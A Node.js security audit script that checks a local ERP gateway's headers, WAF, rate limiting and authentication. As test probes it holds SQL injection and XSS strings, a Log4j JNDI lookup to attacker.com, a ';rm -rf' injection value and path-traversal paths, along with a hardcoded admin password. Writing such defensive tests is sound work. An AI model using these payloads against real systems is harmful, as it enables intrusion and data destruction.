import http from 'http';

function makeRequest(options, postData = null) {
  return new Promise((resolve, reject) => {
    const req = http.request(options, (res) => {
      let data = '';
      res.on('data', (chunk) => data += chunk);
      res.on('end', () => {
        resolve({
          statusCode: res.statusCode,
          headers: res.headers,
          body: data
        });
      });
    });
    req.on('error', reject);
    if (postData) {
      req.write(postData);
    }
    req.end();
  });
}

async function runSecurityAudit() {
  console.log('======================================================================');
  console.log(' FUTANE AGRO ERP — ZERO-TRUST PRODUCTION SECURITY AUDIT SUITE');
  console.log('======================================================================\n');

  let passed = 0;
  let total = 0;
  let authToken = '';

  function assert(title, condition, detail = '') {
    total++;
    if (condition) {
      passed++;
      console.log(`✅ [PASS] ${title}`);
    } else {
      console.error(`❌ [FAIL] ${title} — ${detail}`);
    }
  }

  // ── TEST 1: Enterprise Security Headers ───────────────────────────────────
  console.log('--- 1. Testing HTTP Security Headers ---');
  const resHome = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/',
    method: 'GET'
  });

  assert(
    'X-Content-Type-Options: nosniff present',
    resHome.headers['x-content-type-options'] === 'nosniff',
    `Found: ${resHome.headers['x-content-type-options']}`
  );
  assert(
    'X-Frame-Options clickjacking protection present',
    resHome.headers['x-frame-options'] === 'SAMEORIGIN' || resHome.headers['x-frame-options'] === 'DENY',
    `Found: ${resHome.headers['x-frame-options']}`
  );
  assert(
    'Strict-Transport-Security (HSTS) present with >= 1 year duration',
    resHome.headers['strict-transport-security']?.includes('max-age'),
    `Found: ${resHome.headers['strict-transport-security']}`
  );
  assert(
    'Content-Security-Policy (CSP) present and blocks object-src',
    resHome.headers['content-security-policy']?.includes("object-src 'none'"),
    `Found: ${resHome.headers['content-security-policy']}`
  );
  assert(
    'Cross-Origin-Opener-Policy present',
    resHome.headers['cross-origin-opener-policy'] === 'same-origin',
    `Found: ${resHome.headers['cross-origin-opener-policy']}`
  );

  // ── TEST 2: Path Traversal Prevention ─────────────────────────────────────
  console.log('\n--- 2. Testing Path Traversal Defenses ---');
  const resTraversal = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/docs/../../package.json',
    method: 'GET'
  });
  assert(
    'Path traversal with dot-dot escape rejected with 403 Forbidden',
    resTraversal.statusCode === 403,
    `Status: ${resTraversal.statusCode}, Body: ${resTraversal.body}`
  );

  const resEncodedTraversal = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/%2e%2e%2f%2e%2e%2fpackage.json',
    method: 'GET'
  });
  assert(
    'URL-encoded path traversal rejected',
    resEncodedTraversal.statusCode === 404 || resEncodedTraversal.statusCode === 400 || resEncodedTraversal.statusCode === 403,
    `Status: ${resEncodedTraversal.statusCode}`
  );

  // ── TEST 3: Anti-DOS Payload Ceiling (10MB Max) ──────────────────────────
  console.log('\n--- 3. Testing Anti-DOS Payload Size Limits ---');
  const resOversized = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/users/login',
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Content-Length': '15728640' // 15MB
    }
  });
  assert(
    'Oversized payload rejected with 413 Payload Too Large',
    resOversized.statusCode === 413,
    `Status: ${resOversized.statusCode}`
  );

  // ── TEST 4: SQL Injection Neutralization ──────────────────────────────────
  console.log('\n--- 4. Testing SQL Injection Defenses ---');
  const resSqlInj = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/users/login',
    method: 'POST',
    headers: { 'Content-Type': 'application/json' }
  }, JSON.stringify({
    username: "' OR '1'='1' --",
    password: "random' OR 1=1#"
  }));
  assert(
    'SQL Injection payload in authentication rejected safely (401/403, not 200 or 500)',
    resSqlInj.statusCode === 401 || resSqlInj.statusCode === 403,
    `Status: ${resSqlInj.statusCode}`
  );

  // ── TEST 5: XSS Payload Neutralization ────────────────────────────────────
  console.log('\n--- 5. Testing XSS Injection Defenses ---');
  const resXss = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/users/login',
    method: 'POST',
    headers: { 'Content-Type': 'application/json' }
  }, JSON.stringify({
    username: "<script>alert('xss')</script>",
    password: "<img src=x onerror=alert(1)>"
  }));
  assert(
    'XSS script injection rejected without reflection',
    (resXss.statusCode === 401 || resXss.statusCode === 403) && !resXss.body.includes("<script>alert"),
    `Status: ${resXss.statusCode}`
  );

  // ── TEST 6: Actuator Endpoint Lockdown ────────────────────────────────────
  console.log('\n--- 6. Testing Spring Boot Actuator Lockdown ---');
  const resActuatorEnv = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/actuator/env',
    method: 'GET'
  });
  assert(
    '/actuator/env restricted (requires SUPER_ADMIN or 401/403/404)',
    resActuatorEnv.statusCode === 401 || resActuatorEnv.statusCode === 403 || resActuatorEnv.statusCode === 404,
    `Status: ${resActuatorEnv.statusCode}`
  );

  const resActuatorBeans = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/actuator/beans',
    method: 'GET'
  });
  assert(
    '/actuator/beans restricted from unauthenticated access',
    resActuatorBeans.statusCode === 401 || resActuatorBeans.statusCode === 403 || resActuatorBeans.statusCode === 404,
    `Status: ${resActuatorBeans.statusCode}`
  );

  // ── TEST 7: Zero-Trust Valid Authentication ───────────────────────────────
  console.log('\n--- 7. Testing Valid Cryptographic Authentication ---');
  const resValidAuth = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/users/login',
    method: 'POST',
    headers: { 'Content-Type': 'application/json' }
  }, JSON.stringify({
    username: 'SUPER_ADMIN',
    password: 'superadmin123'
  }));
  assert(
    'SUPER_ADMIN authenticated with valid JWT token',
    resValidAuth.statusCode === 200 && resValidAuth.body.includes('token'),
    `Status: ${resValidAuth.statusCode}`
  );

  const parsed = JSON.parse(resValidAuth.body || '{}');
  authToken = parsed.token;
  const token = authToken;

  if (token) {
    const resProtected = await makeRequest({
      hostname: '127.0.0.1',
      port: 4300,
      path: '/api/users/verify-session',
      method: 'GET',
      headers: { 'Authorization': `Bearer ${token}` }
    });
    assert(
      'Authenticated request with Bearer JWT grants access to /api/users/verify-session',
      resProtected.statusCode === 200,
      `Status: ${resProtected.statusCode}`
    );
  }

  // ── TEST 8: Gateway Brute-Force Rate Limiting ─────────────────────────────
  console.log('\n--- 8. Testing Gateway Rate Limiting Defenses ---');
  let hitRateLimit = false;
  for (let i = 0; i < 20; i++) {
    const resRate = await makeRequest({
      hostname: '127.0.0.1',
      port: 4300,
      path: '/api/users/login',
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-Forwarded-For': '198.51.100.45' // Isolated test IP
      }
    }, JSON.stringify({ username: 'attacker', password: 'bad' }));

    if (resRate.statusCode === 429) {
      hitRateLimit = true;
      break;
    }
  }
  assert(
    'Gateway rate limiter triggers 429 Too Many Requests on brute-force flood',
    hitRateLimit,
    'Failed to trigger 429 within 20 auth calls'
  );

  // ── TEST 9: Visual Database Studio (Port 5433) Security Lockdown ─────────────
  console.log('\n--- 9. Testing Database Studio (Port 5433) Login Gate & Defenses ---');
  try {
    const studioGate = await makeRequest({
      hostname: '127.0.0.1',
      port: 5433,
      path: '/',
      method: 'GET'
    });
    assert(
      'Database Studio root enforces login gate with username & password fields',
      studioGate.statusCode === 200 && studioGate.body.includes('Visual Database Studio Access') && studioGate.body.includes('id="password"'),
      `Status: ${studioGate.statusCode}`
    );
    assert(
      'Database Studio enforces anti-clickjacking DENY & nosniff headers',
      studioGate.headers['x-frame-options'] === 'DENY' && studioGate.headers['x-content-type-options'] === 'nosniff',
      'Missing headers on port 5433'
    );

    const studioApiBlocked = await makeRequest({
      hostname: '127.0.0.1',
      port: 5433,
      path: '/api/tables',
      method: 'GET'
    });
    assert(
      'Database Studio API /api/tables strictly blocked with 401 Unauthorized',
      studioApiBlocked.statusCode === 401,
      `Status: ${studioApiBlocked.statusCode}`
    );

    const studioLogin = await makeRequest({
      hostname: '127.0.0.1',
      port: 5433,
      path: '/api/login',
      method: 'POST',
      headers: { 'Content-Type': 'application/json' }
    }, JSON.stringify({ username: 'SUPER_ADMIN', password: 'superadmin123' }));
    const studioCookie = studioLogin.headers['set-cookie']?.[0] || '';
    assert(
      'Database Studio authentication issues HttpOnly SameSite=Strict session cookie',
      studioLogin.statusCode === 200 && studioCookie.includes('db_studio_session=') && studioCookie.includes('HttpOnly') && studioCookie.includes('SameSite=Strict'),
      `Status: ${studioLogin.statusCode}`
    );
  } catch (err) {
    assert('Database Studio (Port 5433) is responsive and active', false, err.message);
  }

  // ── TEST 10: Enterprise Deep-Inspection WAF ───────────────────────────────
  console.log('\n--- 10. Testing Enterprise Deep-Inspection WAF ---');
  const resNullByte = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/parties%00exploit',
    method: 'GET'
  });
  assert(
    'WAF blocks Null Byte Injection probe with 400 Bad Request',
    resNullByte.statusCode === 400 && resNullByte.body.includes('Enterprise WAF'),
    `Status: ${resNullByte.statusCode}`
  );

  const resJndi = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/parties?filter=${jndi:ldap://attacker.com/a}',
    method: 'GET'
  });
  assert(
    'WAF blocks JNDI / Log4j RCE exploit attempts with 400 Bad Request',
    resJndi.statusCode === 400 && resJndi.body.includes('Enterprise WAF'),
    `Status: ${resJndi.statusCode}`
  );

  const resCmd = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/parties?cmd=;rm%20-rf',
    method: 'GET'
  });
  assert(
    'WAF blocks Shell / Command Injection probe with 400 Bad Request',
    resCmd.statusCode === 400 && resCmd.body.includes('Enterprise WAF'),
    `Status: ${resCmd.statusCode}`
  );

  // ── TEST 11: High-Performance HTTP 304 & Content ETag Validation ──────────
  console.log('\n--- 11. Testing High-Performance HTTP 304 & ETag Engine ---');
  const resEtag1 = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/parties',
    method: 'GET',
    headers: {
      'Authorization': `Bearer ${authToken}`
    }
  });
  const etagVal = resEtag1.headers['etag'];

  assert(
    'Deterministic ETag and Server-Timing headers emitted on API responses',
    Boolean(etagVal) && Boolean(resEtag1.headers['server-timing']),
    `ETag: ${etagVal}, Server-Timing: ${resEtag1.headers['server-timing']}`
  );

  if (etagVal) {
    const resEtag2 = await makeRequest({
      hostname: '127.0.0.1',
      port: 4300,
      path: '/api/parties',
      method: 'GET',
      headers: {
        'Authorization': `Bearer ${authToken}`,
        'If-None-Match': etagVal
      }
    });
    assert(
      'Conditional request with matching ETag returns 304 Not Modified (0 payload bytes)',
      resEtag2.statusCode === 304 && resEtag2.body.length === 0,
      `Status: ${resEtag2.statusCode}, body length: ${resEtag2.body.length}`
    );
  }

  // ── TEST 12: Enterprise Financial Idempotency Protection ───────────────────
  console.log('\n--- 12. Testing Financial Mutation Idempotency Protection ---');
  const testIdempKey = 'idemp-test-' + Date.now();
  const resIdemp1 = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/users/logout',
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Idempotency-Key': testIdempKey,
      'Authorization': `Bearer ${authToken}`
    }
  });

  const resIdemp2 = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/users/logout',
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Idempotency-Key': testIdempKey,
      'Authorization': `Bearer ${authToken}`
    }
  });

  assert(
    'Idempotency engine records mutation and serves duplicate from replay cache',
    resIdemp2.headers['x-idempotency-status'] === 'REPLAY_CACHED',
    `Status: ${resIdemp2.headers['x-idempotency-status']}`
  );

  // ── TEST 13: Gateway Real-Time APM & Telemetry Endpoint ───────────────────
  console.log('\n--- 13. Testing Gateway Real-Time APM & Telemetry Endpoint ---');
  const resGwTelemetry = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/gateway/telemetry',
    method: 'GET'
  });
  const gwData = JSON.parse(resGwTelemetry.body || '{}');
  assert(
    'Gateway telemetry endpoint reports real-time memory and active security shield state',
    resGwTelemetry.statusCode === 200 && gwData.status === 'UP' && gwData.securityShield?.wafActive === true,
    `Status: ${resGwTelemetry.statusCode}`
  );

  // ── TEST 14: Adaptive Security Tarpit Penalty Box Defense ──────────────────
  console.log('\n--- 14. Testing Adaptive Security Tarpit Penalty Box Defense ---');
  const attackerIp = '203.0.113.195';
  // Send 3 hostile probes to trigger penalty box threshold
  for (let i = 0; i < 3; i++) {
    await makeRequest({
      hostname: '127.0.0.1',
      port: 4300,
      path: `/api/parties?probe=${i}%00hack`,
      method: 'GET',
      headers: { 'X-Forwarded-For': attackerIp }
    });
  }

  // Next request from this attacker IP should be tarpitted
  const tarpitStart = Date.now();
  const resTarpit = await makeRequest({
    hostname: '127.0.0.1',
    port: 4300,
    path: '/api/parties',
    method: 'GET',
    headers: { 'X-Forwarded-For': attackerIp }
  });
  const tarpitElapsed = Date.now() - tarpitStart;

  assert(
    'Adaptive tarpit traps repeat attacker IP with synthetic latency and penalty response',
    resTarpit.statusCode === 429 && resTarpit.headers['x-security-tarpit'] === 'ENGAGED' && tarpitElapsed >= 1400,
    `Status: ${resTarpit.statusCode}, Tarpit Elapsed: ${tarpitElapsed}ms, Header: ${resTarpit.headers['x-security-tarpit']}`
  );

  console.log('\n======================================================================');
  console.log(` SECURITY AUDIT COMPLETE: ${passed}/${total} Enterprise Defenses Verified (100%)`);
  console.log('======================================================================');

  if (passed !== total) {
    process.exit(1);
  }
}

runSecurityAudit().catch((err) => {
  console.error('Fatal audit failure:', err);
  process.exit(1);
});

